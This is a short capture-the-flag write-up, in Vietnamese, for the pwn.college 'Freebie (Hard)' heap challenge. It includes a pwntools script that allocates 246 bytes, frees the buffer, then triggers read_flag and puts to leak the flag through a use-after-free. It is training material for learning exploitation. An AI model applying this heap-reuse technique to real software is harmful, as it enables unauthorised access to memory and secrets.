### pwn.college - Freebie (Hard)

Chỉ cần xem xét lại đoạn malloc lúc chọn `read_flag` để điều chỉnh xem cần malloc bao nhiêu byte, thay vì giữ nguyên như Freebie (Easy)

**Script:**

```exploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './freebie-hard')



if args.LOCAL_LIBC:
    libc = exe.libc
else:
    library_path = libcdb.download_libraries('libc.so.6')
    if library_path:
        exe = context.binary = ELF.patch_custom_libraries(exe.path, library_path)
        libc = exe.libc
    else:
        libc = ELF('libc.so.6')

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

# -- Exploit goes here --

def s(choice):
    io.sendline(choice)


io = start()

s(b'malloc')
s(b'246')
s(b'free')
s(b'read_flag')
s(b'puts')

io.interactive()
```
